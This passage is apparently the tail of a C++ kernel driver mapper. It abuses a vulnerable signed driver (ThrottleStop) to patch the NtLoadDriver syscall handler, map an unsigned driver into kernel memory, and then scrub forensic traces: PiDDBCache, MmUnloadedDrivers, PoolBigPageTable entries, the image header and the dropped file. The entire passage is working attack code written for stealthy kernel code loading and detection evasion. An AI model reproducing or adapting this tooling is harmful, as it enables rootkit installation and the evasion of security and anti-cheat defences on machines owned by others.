        HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
        auto pNtLoadDriver = reinterpret_cast<fn_nt_load_driver_t>(
            ntdll ? GetProcAddress(ntdll, "NtLoadDriver") : nullptr);
        if (!pNtLoadDriver) { ERR("GetProcAddress(ntdll!NtLoadDriver) failed"); break; }

        LOG("invoking hooked syscall (NtLoadDriver with param block @ 0x%llx)...", (unsigned long long)&lp);
        NTSTATUS syscall_ret = pNtLoadDriver(reinterpret_cast<PUNICODE_STRING>(&lp));
        LOG("syscall returned 0x%08X (%s)", (uint32_t)syscall_ret, stat_str((uint32_t)syscall_ret));

        // restore immediately; only report cleared + wipe the cave when the original
        // prologue is confirmed back by readback. if restore fails the cave MUST stay
        // intact so the still-installed jmp lands on valid code instead of zeroed pool.
        if (restore_handler_bytes(pm, handler_pa, orig_handler, 8, 12)) {
            handler_patched = false;
            OK("handler restored and verified (8 bytes)");
        } else {
            ERR("CRITICAL: failed to restore NtLoadDriver handler after 12 attempts!");
        }

        if (!handler_patched) {
            std::vector<uint8_t> zeros(kLoaderBlob_size, 0);
            if (!pm.write(cave_pa, zeros.data(), zeros.size())) ERR("cave wipe failed");
            else {
                uint8_t rb[16] = {};
                pm.read(cave_pa, rb, 16);
                bool allz = true; for (uint8_t b : rb) if (b) allz = false;
                if (allz) OK("code cave wiped and verified zero");
                else ERR("code cave wipe verification failed");
            }
        } else {
            WARN("code cave left intact (handler still redirects to it; blob rejects foreign calls cleanly)");
        }

        LOG("staging status = %llu (0=OK, 1=alloc, 2=reloc, 3=import module, 4=import func, 5=bad params)",
            (unsigned long long)lp.status);
        LOG("alloc_base = 0x%llx, alloc_total = 0x%llx, entry_rva = 0x%x",
            (unsigned long long)lp.alloc_base, (unsigned long long)lp.alloc_total, pd.entry_rva);
        LOG("driver_status = 0x%08X (%s)", (uint32_t)lp.driver_status, stat_str((uint32_t)lp.driver_status));
        LOG("scrub_status = 0x%llx (piddb_del=%d unloaded_clear=%d dpc_armed=%d dpc_blob=%d piddb_skip=%d unloaded_skip=%d dpc_skip=%d name_cleared=%d name_skip=%d)",
            (unsigned long long)lp.scrub_status,
            (lp.scrub_status & LP_SCRUB_PIDDB_DELETED) ? 1 : 0,
            (lp.scrub_status & LP_SCRUB_UNLOADED_CLEAR) ? 1 : 0,
            (lp.scrub_status & LP_SCRUB_DPC_ARMED) ? 1 : 0,
            (lp.scrub_status & LP_SCRUB_DPC_BLOB_COPY) ? 1 : 0,
            (lp.scrub_status & LP_SCRUB_PIDDB_SKIPPED) ? 1 : 0,
            (lp.scrub_status & LP_SCRUB_UNLOADED_SKIP) ? 1 : 0,
            (lp.scrub_status & LP_SCRUB_DPC_SKIPPED) ? 1 : 0,
            (lp.scrub_status & LP_SCRUB_NAME_CLEARED) ? 1 : 0,
            (lp.scrub_status & LP_SCRUB_NAME_SKIPPED) ? 1 : 0);
        if (lp.scrub_status & LP_SCRUB_NAME_CLEARED)
            OK("helper driver BaseDllName cleared before unload (MiRememberUnloadedDriver will skip it)");
        if (lp.scrub_status & LP_SCRUB_NAME_SKIPPED)
            WARN("helper driver name could not be cleared before unload (MmUnloadedDrivers trace relies on DPC scrub)");
        LOG("diag: piddb_total=%llu piddb_flags=0x%llx (found=%llu deleted=%llu namebytes=%llu) valid=%llu",
            (unsigned long long)lp.diag[LP_DIAG_PIDDB_TOTAL],
            (unsigned long long)lp.diag[LP_DIAG_PIDDB_FLAGS],
            (unsigned long long)(lp.diag[LP_DIAG_PIDDB_FLAGS] & 1),
            (unsigned long long)((lp.diag[LP_DIAG_PIDDB_FLAGS] >> 1) & 1),
            (unsigned long long)(lp.diag[LP_DIAG_PIDDB_FLAGS] >> 8),
            (unsigned long long)lp.diag[LP_DIAG_PIDDB_VALID]);
        LOG("diag: unloaded valid=%llu matches=%llu cleared=%llu",
            (unsigned long long)lp.diag[LP_DIAG_UNL_VALID],
            (unsigned long long)lp.diag[LP_DIAG_UNL_MATCHES],
            (unsigned long long)lp.diag[LP_DIAG_UNL_CLEARED]);
        LOG("diag: entry method=%llu (1=fake DRIVER_OBJECT, 2=IoCreateDriver fallback, 3=raw NULL call), extra=0x%llx",
            (unsigned long long)lp.diag[LP_DIAG_ENTRY_METHOD], (unsigned long long)lp.diag[LP_DIAG_EXTRA]);
        if (lp.diag[LP_DIAG_ENTRY_METHOD] == 2)
            WARN("IoCreateDriver fallback used: a driver object named \\Driver\\hypermap was created by the I/O manager");
        if (lp.diag[LP_DIAG_ENTRY_METHOD] == 3)
            WARN("raw NULL DriverObject call used: driver must not dereference DriverObject/RegistryPath");
        {
            char mod16[17] = {}; char fn16[17] = {};
            memcpy(mod16, &lp.diag[LP_DIAG_FAIL_MOD_LO], 16);
            memcpy(fn16, &lp.diag[LP_DIAG_FAIL_FN_LO], 16);
            if (mod16[0]) LOG("diag: failing import module='%s' function='%s'", mod16, fn16);
        }
        if (lp.scrub_status & LP_SCRUB_PIDDB_SKIPPED)
            WARN("PiDDBCache scrub was SKIPPED (globals not safely resolved/validated for this nt build)");
        if (lp.scrub_status & LP_SCRUB_UNLOADED_SKIP)
            WARN("MmUnloadedDrivers array scrub was SKIPPED (no verified MmUnloadedDrivers offset for this nt build; pre-unload name clear covers new traces)");
        if ((lp.scrub_status & LP_SCRUB_DPC_SKIPPED) && !(lp.scrub_status & LP_SCRUB_DPC_ARMED))
            WARN("deferred scrub DPC was SKIPPED (no verified MmUnloadedDrivers offset or dpc blob/exports missing)");
        if (lp.status == LP_STATUS_OK && lp.alloc_base) {
            mapped = true;
            OK("driver MAPPED at kernel VA 0x%llx", (unsigned long long)lp.alloc_base);
        } else {
            ERR("mapping failed, status=%llu", (unsigned long long)lp.status);
        }

        if (mapped) {
            if (lp.verify_marker == LP_VERIFY_MAGIC) OK("mapped image header verified erased (zero)");
            else WARN("mapped image header NOT verified zero (marker=0x%llx)", (unsigned long long)lp.verify_marker);
            if (lp.bigpool_status == 1) OK("PoolBigPageTable entry cleared (executable pool allocation hidden)");
            else if (lp.bigpool_status == 2) WARN("PoolBigPageTable entry found but size/tag validation failed - not cleared");
            else if (lp.bigpool_status == 0x10) WARN("PoolBigPageTable cleanup skipped (table global not resolved for this nt build)");
            else if (lp.bigpool_status == 0x11) WARN("PoolBigPageTable size invalid - not cleared");
            else if (lp.bigpool_status == 0x12) WARN("PoolBigPageTable entry probe hit invalid memory - not cleared");
            else WARN("PoolBigPageTable entry not found/not cleared (status=%llu)", (unsigned long long)lp.bigpool_status);
        }
        success = mapped;
    } while (false);

    if (handler_patched) {
        if (restore_handler_bytes(pm, handler_pa, orig_handler, 8, 12)) {
            handler_patched = false;
            OK("handler restored and verified in error path (8 bytes)");
        } else {
            ERR("CRITICAL: error-path handler restore failed after 12 attempts - reboot Windows now!");
            hint("NtLoadDriver handler could not be restored; reboot Windows now (the code cave was left intact so foreign NtLoadDriver calls fail cleanly instead of crashing)");
        }
    }
    if (cave_written && !handler_patched) {
        std::vector<uint8_t> zeros(kLoaderBlob_size, 0);
        if (!pm.write(cave_pa, zeros.data(), zeros.size())) WARN("error-path cave wipe failed");
    }

    pm.close();
    stop_byovd();

    if (mapped && (lp.scrub_status & LP_SCRUB_DPC_ARMED)) {
        LOG("waiting 11s for deferred MmUnloadedDrivers scrub DPC...");
        for (int i=0; i < 11; i++) {
            Sleep(1000);
            DBG("deferred scrub wait: %d/11 s", i + 1);
        }
    } else if (mapped && !(lp.scrub_status & LP_SCRUB_NAME_CLEARED)) {
        WARN("deferred scrub DPC was not armed; MmUnloadedDrivers may still contain pwrmon.sys");
    } else if (mapped) {
        LOG("unloaded-driver name was cleared before unload; no MmUnloadedDrivers entry expected");
    }

    if (!success) hint("mapping failed, check hypermap.log");
    if (success) {
        OK("SUCCESS: %s mapped at 0x%llx (resident until reboot)",
           to_str(opt.driver_path).c_str(), (unsigned long long)lp.alloc_base);
        OK("driver entry status 0x%08X; traces scrubbed; ThrottleStop unloaded and drop file removed",
           (uint32_t)lp.driver_status);
    } else {
        ERR("FAILED: driver was not mapped. Check the log above for the failing stage.");
    }
    finish(success ? 0 : 1);
}
